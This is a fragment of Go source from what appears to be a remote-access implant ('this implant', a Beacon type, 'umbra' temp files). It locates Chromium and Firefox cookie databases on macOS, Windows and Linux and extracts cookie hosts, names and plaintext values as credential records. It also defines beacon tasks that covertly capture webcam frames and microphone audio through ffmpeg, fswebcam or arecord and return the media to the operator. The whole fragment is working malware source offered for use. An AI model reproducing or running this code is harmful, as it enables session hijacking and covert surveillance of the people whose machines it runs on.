	for _, line := range strings.Split(text, "\n") {
		trimmed := strings.TrimSpace(line)
		if trimmed == "" {
			continue
		}
		out = append(out, trimmed)
	}
	return out
}

// scanStrings reads the printable runs of a text: the strings of it.
func scanStrings(data []byte) []string {
	var out []string
	var current strings.Builder
	for _, b := range data {
		if b >= 0x20 && b < 0x7f {
			current.WriteByte(b)
			continue
		}
		if current.Len() >= minSecretString {
			out = append(out, current.String())
		}
		current.Reset()
	}
	if current.Len() >= minSecretString {
		out = append(out, current.String())
	}
	return out
}

// readTrimmed reads a file and returns it without the spaces around it.
func readTrimmed(path string) string {
	data, err := os.ReadFile(path)
	if err != nil {
		return ""
	}
	return strings.TrimSpace(string(data))
}

// sensesReport builds the report of a family.
func sensesReport(kind, head string, lines []string) []byte {
	var out strings.Builder
	out.WriteString(kind + ": " + head + "\n")
	for _, line := range lines {
		out.WriteString("  " + line + "\n")
	}
	return []byte(out.String())
}

// chromiumCookieStores are the cookie stores of the Chromium
// browsers: `Cookies` beside the login database, and
// `Network/Cookies` in the profiles that moved it there.
func chromiumCookieStores() []chromiumBrowser {
	local := ""
	switch runtime.GOOS {
	case "darwin":
		local = filepath.Join(os.Getenv("HOME"), "Library/Application Support")
	case "windows":
		local = os.Getenv("LOCALAPPDATA")
	default:
		local = filepath.Join(os.Getenv("HOME"), ".config")
	}
	folders := [][2]string{
		{"chrome", "Google/Chrome"},
		{"edge", "Microsoft/Edge"},
		{"brave", "BraveSoftware/Brave-Browser"},
		{"chromium", "chromium"},
	}
	var out []chromiumBrowser
	for _, folder := range folders {
		root := filepath.Join(local, folder[1])
		entries, err := os.ReadDir(root)
		if err != nil {
			continue
		}
		for _, entry := range entries {
			if !entry.IsDir() {
				continue
			}
			for _, rel := range []string{"Cookies", "Network/Cookies"} {
				path := filepath.Join(root, entry.Name(), rel)
				if _, err := os.Stat(path); err == nil {
					out = append(out, chromiumBrowser{name: folder[0], path: path})
				}
			}
		}
	}
	return out
}

// chromiumCookies reads one Chromium cookie store.
//
// The host and the name are in the clear; the value is a `v10` blob
// under the browser's master key, which this implant does not hold:
// a sealed cookie is reported sealed, and a legacy store that kept
// the value in the clear is read as it lies.
func chromiumCookies(path, browser string) ([]credentialRecord, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, fmt.Errorf("the database could not be read: %w", err)
	}
	db, err := openSqlite(data)
	if err != nil {
		return nil, err
	}
	root, columns, err := db.table("cookies")
	if err != nil {
		return nil, err
	}
	hostAt := sqliteColumnIndex(columns, "host_key")
	nameAt := sqliteColumnIndex(columns, "name")
	encAt := sqliteColumnIndex(columns, "encrypted_value")
	plainAt := sqliteColumnIndex(columns, "value")
	if hostAt < 0 || nameAt < 0 {
		return nil, fmt.Errorf("the cookies table has no host_key or name column")
	}
	rows, err := db.rows(root)
	if err != nil {
		return nil, err
	}
	var out []credentialRecord
	for _, row := range rows {
		host := cellText(row, hostAt)
		name := cellText(row, nameAt)
		if host == "" && name == "" {
			continue
		}
		record := credentialRecord{
			Kind:    "cookie",
			Source:  browser,
			Target:  host,
			Account: name,
		}
		blob := sqliteBlobOf(row, encAt)
		plain := cellText(row, plainAt)
		switch {
		case len(blob) > 0:
			record.Confidence = 40
			record.Note = "the cookie is stored encrypted and this implant has no master key to open it"
		case plain != "":
			record.Confidence = 90
			record.Note = "the cookie of the browser, in the clear"
			record.Secret = plain
			record.Length = uint64(len(plain))
		}
		out = append(out, record)
	}
	if len(out) == 0 {
		return nil, fmt.Errorf("the store holds no cookie of this user")
	}
	return out, nil
}

// firefoxCookieStores are the cookie stores of Firefox:
// `cookies.sqlite` in each profile, the values in the clear.
func firefoxCookieStores() []string {
	base := ""
	switch runtime.GOOS {
	case "darwin":
		base = filepath.Join(os.Getenv("HOME"), "Library/Application Support")
	case "windows":
		base = os.Getenv("APPDATA")
	default:
		base = filepath.Join(os.Getenv("HOME"), ".mozilla")
	}
	profiles := filepath.Join(base, "Firefox", "Profiles")
	entries, err := os.ReadDir(profiles)
	if err != nil {
		return nil
	}
	var out []string
	for _, entry := range entries {
		path := filepath.Join(profiles, entry.Name(), "cookies.sqlite")
		if _, err := os.Stat(path); err == nil {
			out = append(out, path)
		}
	}
	return out
}

// firefoxCookies reads one Firefox cookie store.
func firefoxCookies(path string) ([]credentialRecord, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, fmt.Errorf("the database could not be read: %w", err)
	}
	db, err := openSqlite(data)
	if err != nil {
		return nil, err
	}
	root, columns, err := db.table("moz_cookies")
	if err != nil {
		return nil, err
	}
	hostAt := sqliteColumnIndex(columns, "host")
	nameAt := sqliteColumnIndex(columns, "name")
	valueAt := sqliteColumnIndex(columns, "value")
	if hostAt < 0 || nameAt < 0 || valueAt < 0 {
		return nil, fmt.Errorf("the moz_cookies table has no host, name or value column")
	}
	rows, err := db.rows(root)
	if err != nil {
		return nil, err
	}
	var out []credentialRecord
	for _, row := range rows {
		host := cellText(row, hostAt)
		name := cellText(row, nameAt)
		value := cellText(row, valueAt)
		if host == "" && name == "" {
			continue
		}
		record := credentialRecord{
			Kind:       "cookie",
			Source:     "firefox",
			Target:     host,
			Account:    name,
			Confidence: 90,
			Note:       "the cookie of the browser, in the clear",
			Secret:     value,
			Length:     uint64(len(value)),
		}
		out = append(out, record)
	}
	if len(out) == 0 {
		return nil, fmt.Errorf("the store holds no cookie of this user")
	}
	return out, nil
}

// The camera and the microphone.
//
// Neither device has a driver in the implant: a frame of the camera
// or a few seconds of the microphone is the work of the capture
// tools of the system (ffmpeg and its platform friends).  A machine
// without the tools answers with the list of what was tried, never
// with invented media.

// maxMediaBytes is the most media one capture may carry.
const maxMediaBytes = 32 * 1024 * 1024

// taskMediaCamera is one frame of the camera, as JPEG bytes.
func (b *Beacon) taskMediaCamera(args map[string]any) Outcome {
	device, _ := args["device"].(string)
	format, input := cameraCaptureInput(device)
	tried := []string{"ffmpeg"}
	ffmpeg := []string{"-hide_banner", "-loglevel", "error", "-y", "-f", format, "-i", input,
		"-frames:v", "1", "-f", "image2pipe", "-vcodec", "mjpeg", "-"}
	if data, ok := runCaptureTool("ffmpeg", ffmpeg, 30*time.Second); ok && len(data) > 128 {
		if len(data) > maxMediaBytes {
			return Outcome{Code: 1, Err: fmt.Sprintf("the capture is %d bytes, over the %d the implant will carry", len(data), maxMediaBytes)}
		}
		return Outcome{Code: 0, Out: data, Extra: map[string]any{"format": "mjpeg", "bytes": uint64(len(data))}}
	}
	if runtime.GOOS != "windows" && runtime.GOOS != "darwin" {
		// fswebcam writes a file; the pipe-shaped tools above speak
		// stdout, a file is the shape this one speaks.
		path := filepath.Join(os.TempDir(), fmt.Sprintf("umbra-camera-%d.jpg", os.Getpid()))
		tried = append(tried, "fswebcam")
		if _, ok := runCaptureTool("fswebcam", []string{"-r", "640x480", "--no-banner", "-d", input, path}, 30*time.Second); ok {
			if data, err := os.ReadFile(path); err == nil && len(data) > 128 {
				if len(data) > maxMediaBytes {
					os.Remove(path)
					return Outcome{Code: 1, Err: fmt.Sprintf("the capture is %d bytes, over the %d the implant will carry", len(data), maxMediaBytes)}
				}
				os.Remove(path)
				return Outcome{Code: 0, Out: data, Extra: map[string]any{"format": "mjpeg", "bytes": uint64(len(data))}}
			}
		}
		os.Remove(path)
	}
	return Outcome{Code: 1, Err: fmt.Sprintf("the camera could not be read: none of %s answered (no capture device, or no capture tool installed)", strings.Join(tried, ", "))}
}

// taskMediaMic is a few seconds of the microphone, as WAV bytes.
func (b *Beacon) taskMediaMic(args map[string]any) Outcome {
	device, _ := args["device"].(string)
	seconds := i64Or(args, "seconds", 5)
	if seconds < 1 {
		seconds = 1
	}
	if seconds > 120 {
		seconds = 120
	}
	format, input := microphoneCaptureInput(device)
	tried := []string{"ffmpeg"}
	ffmpeg := []string{"-hide_banner", "-loglevel", "error", "-y", "-f", format, "-i", input,
		"-t", strconv.FormatInt(seconds, 10), "-f", "wav", "-"}
	timeout := time.Duration(seconds+15) * time.Second
	if data, ok := runCaptureTool("ffmpeg", ffmpeg, timeout); ok && len(data) > 128 {
		if len(data) > maxMediaBytes {
			return Outcome{Code: 1, Err: fmt.Sprintf("the capture is %d bytes, over the %d the implant will carry", len(data), maxMediaBytes)}
		}
		return Outcome{Code: 0, Out: data, Extra: map[string]any{"format": "wav", "bytes": uint64(len(data)), "seconds": uint64(seconds)}}
	}
	if runtime.GOOS != "windows" && runtime.GOOS != "darwin" {
		// arecord is the other voice of ALSA: with no file named it
		// writes the WAV to its stdout.
		tried = append(tried, "arecord")
		if data, ok := runCaptureTool("arecord", []string{"-d", strconv.FormatInt(seconds, 10)}, timeout); ok && len(data) > 128 {
			if len(data) > maxMediaBytes {
				return Outcome{Code: 1, Err: fmt.Sprintf("the capture is %d bytes, over the %d the implant will carry", len(data), maxMediaBytes)}
			}
			return Outcome{Code: 0, Out: data, Extra: map[string]any{"format": "wav", "bytes": uint64(len(data)), "seconds": uint64(seconds)}}
		}
	}
	return Outcome{Code: 1, Err: fmt.Sprintf("the microphone could not be read: none of %s answered (no capture device, or no capture tool installed)", strings.Join(tried, ", "))}
}

// cameraCaptureInput is the capture format and input of the camera,
// ffmpeg-shaped.
func cameraCaptureInput(device string) (string, string) {
	switch runtime.GOOS {
	case "darwin":
		if device == "" {
			device = "0"
		}
		return "avfoundation", device
	case "windows":
		if device == "" {
			device = "Integrated Camera"
		}
		return "dshow", "video=" + device
	default:
		if device == "" {
			device = "/dev/video0"
		}
		return "video4linux2", device
	}
}

// microphoneCaptureInput is the capture format and input of the
// microphone, ffmpeg-shaped.
func microphoneCaptureInput(device string) (string, string) {
	switch runtime.GOOS {
	case "darwin":
		if device == "" {
			device = "0"
		}
		return "avfoundation", ":" + device
	case "windows":
		if device == "" {
			device = "Microphone"
		}
		return "dshow", "audio=" + device
	default:
		if device == "" {
			device = "default"
		}
		return "alsa", device
	}
}

// runCaptureTool runs one capture tool and returns its stdout.  A
// tool that does not answer within the timeout is killed, and the
// caller hears about the tools that were tried, not a hang.
func runCaptureTool(name string, args []string, timeout time.Duration) ([]byte, bool) {
	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()
	cmd := exec.CommandContext(ctx, name, args...)
	out, err := cmd.Output()
	if err != nil {
		return nil, false
	}
	return out, true
}
